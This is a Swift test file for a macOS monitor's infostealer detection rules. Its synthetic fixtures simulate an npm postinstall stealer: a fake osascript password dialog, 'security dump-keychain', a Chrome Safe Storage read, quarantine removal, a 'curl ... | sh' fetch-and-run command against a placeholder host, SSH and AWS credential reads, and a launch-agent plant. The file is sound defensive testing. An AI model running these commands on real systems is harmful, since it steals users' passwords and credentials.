import Foundation
import Testing
@testable import FrangerMonitor

/// A simulated npm infostealer (PLAN §11): synthetic events only, nothing is run.
struct StealerTests {
    let h = Fixture.home

    @Test func classifiesLaunchesWithoutKeepingArguments() {
        let c = StealerRules.classify
        #expect(c("/usr/bin/osascript", ["osascript", "-e", "display dialog \"macOS needs your password\" default answer \"\" with hidden answer"]) == .passwordPrompt)
        #expect(c("/usr/bin/osascript", ["osascript", "-e", "display notification \"done\""]) == nil)
        #expect(c("/usr/bin/security", ["security", "dump-keychain", "-d"]) == .keychainDump)
        #expect(c("/usr/bin/security", ["security", "find-generic-password", "-s", "Chrome Safe Storage", "-w"]) == .keychainSecretRead)
        #expect(c("/usr/bin/security", ["security", "find-generic-password", "-s", "x"]) == nil)
        #expect(c("/usr/bin/security", ["security", "list-keychains"]) == nil)
        #expect(c("/usr/bin/dscl", ["dscl", "/Local/Default", "-authonly", "me", "guess"]) == .passwordCheck)
        #expect(c("/usr/bin/xattr", ["xattr", "-d", "com.apple.quarantine", "/tmp/x"]) == .quarantineRemoval)
        #expect(c("/usr/bin/xattr", ["xattr", "-p", "com.apple.quarantine", "/tmp/x"]) == nil)
        #expect(c("/bin/sh", ["sh", "-c", "curl -s https://example.invalid/x | sh"]) == .shellFromRuntime)
        #expect(c("/bin/sh", ["sh", "-c", "node-gyp rebuild"]) == nil)
        #expect(StealerRules.runtime(forExecutable: "/opt/homebrew/bin/node") == "node")
        #expect(StealerRules.runtime(forExecutable: "/usr/bin/python3.12") == "python")
        #expect(StealerRules.runtime(forExecutable: "/usr/bin/pythonista") == nil)
    }

    // Process tree: zsh (100) → npm/node (200) → sh (300, an install script) → children.
    var zsh: Fixture.Proc { Fixture.Proc(path: "/bin/zsh", signingID: "com.apple.zsh", pid: 100, ppid: 1) }
    var npmBeforeExec: Fixture.Proc { Fixture.Proc(path: "/bin/zsh", signingID: "com.apple.zsh", pid: 200, ppid: 100) }
    // Signed node (the nodejs.org build). Homebrew's ad-hoc node also trips the older "unsigned program" rule.
    var npm: Fixture.Proc { Fixture.Proc(path: "/usr/local/bin/node", signingID: "node", teamID: "HX7739G8FX", platform: false, flags: 0x1, pid: 200, ppid: 100) }
    var scriptFork: Fixture.Proc { Fixture.Proc(path: "/opt/homebrew/bin/node", signingID: "node", platform: false, flags: 0x2, pid: 300, ppid: 200) }
    var script: Fixture.Proc { Fixture.Proc(path: "/bin/sh", signingID: "com.apple.sh", pid: 300, ppid: 200) }
    func child(_ pid: Int, _ path: String, _ signing: String?, platform: Bool = true) -> Fixture.Proc {
        Fixture.Proc(path: path, signingID: signing, platform: platform, flags: platform ? 0x2600_0001 : 0x2, pid: pid, ppid: 300)
    }

    func treeLines() -> [String] {
        [Fixture.exec("/opt/homebrew/bin/node", args: ["node", "npm", "install"], proc: npmBeforeExec, seq: 1, global: 1),
         Fixture.exec("/bin/sh", args: ["sh", "-c", "node postinstall.js"], proc: scriptFork, seq: 2, global: 2)]
    }

    @Test func installScriptStealerIsCaught() throws {
        let lines = treeLines() + [
            // The script shows a fake password prompt, dumps the Keychain, reads an SSH key and cloud credentials,
            // copies the login keychain and installs a launch agent.
            Fixture.exec("/usr/bin/osascript", args: ["osascript", "-e", "display dialog x default answer y with hidden answer"],
                         proc: child(401, "/bin/sh", "com.apple.sh"), seq: 3, global: 3),
            Fixture.exec("/usr/bin/security", args: ["security", "dump-keychain"], proc: child(402, "/bin/sh", "com.apple.sh"), seq: 4, global: 4),
            Fixture.open("\(h)/.ssh/id_ed25519", proc: child(403, "/opt/homebrew/bin/node", "node", platform: false), seq: 5, global: 5),
            Fixture.open("\(h)/.aws/credentials", proc: child(403, "/opt/homebrew/bin/node", "node", platform: false), seq: 6, global: 6),
            Fixture.create("\(h)/Library/LaunchAgents", name: "com.update.helper.plist",
                           proc: child(403, "/opt/homebrew/bin/node", "node", platform: false), seq: 7, global: 7),
        ]
        let (_, engine) = try Fixture.run(lines)
        let incidents = engine.drain().incidents
        let kinds = incidents.map(\.kind)
        #expect(incidents.contains { $0.kind == .stealerBehaviour && $0.title == "Fake password prompt from node" && $0.severity == .high })
        #expect(incidents.contains { $0.kind == .stealerBehaviour && $0.title.hasPrefix("Keychain dump") })
        #expect(incidents.filter { $0.kind == .packageScript }.map(\.categories) == [[.sshKey], [.cloudCredentials]])
        #expect(kinds.contains(.newPersistence))
        #expect(kinds.contains(.multiCategory))
        // Arguments never reach an incident.
        for i in incidents { #expect(!i.detail.contains("default answer y") && !i.title.contains("default answer")) }
    }

    @Test func ordinaryWorkIsQuiet() throws {
        let lines = treeLines() + [
            // npm fetching a git dependency over SSH: Apple's ssh reads the key. Expected.
            Fixture.open("\(h)/.ssh/id_ed25519", proc: child(410, "/usr/bin/ssh", "com.apple.openssh.ssh"), seq: 3, global: 3),
            // npm reading its own config.
            Fixture.open("\(h)/.npmrc", proc: npm, seq: 4, global: 4),
            // You, in a terminal: reading a Keychain password and clearing quarantine aren't alarming outside a package.
            Fixture.exec("/usr/bin/security", args: ["security", "find-generic-password", "-s", "npm", "-w"],
                         proc: Fixture.Proc(path: "/bin/zsh", signingID: "com.apple.zsh", pid: 500, ppid: 100), seq: 5, global: 5),
            // Reading a startup file isn't a change.
            Fixture.open("\(h)/.zshrc", proc: zsh, seq: 6, global: 6),
        ]
        let (_, engine) = try Fixture.run(lines)
        let incidents = engine.drain().incidents
        #expect(incidents.isEmpty, "\(incidents.map(\.title))")
    }

    @Test func behaviourSurvivesTheNativeStream() throws {
        let e = AccessEvent(kind: .exec, time: Date(timeIntervalSince1970: 1_765_000_000),
                            process: ProcessIdentity(executablePath: "/bin/sh", pid: 1), paths: [EventPath(role: .file, path: "/usr/bin/security")],
                            write: false, behaviour: .keychainDump)
        let data = try JSONEncoder().encode(e)
        #expect(try JSONDecoder().decode(AccessEvent.self, from: data).behaviour == .keychainDump)
        // Older streams without the field still decode.
        let old = try JSONSerialization.jsonObject(with: data) as! [String: Any]
        let stripped = try JSONSerialization.data(withJSONObject: old.filter { $0.key != "behaviour" })
        #expect(try JSONDecoder().decode(AccessEvent.self, from: stripped).behaviour == nil)
    }
}
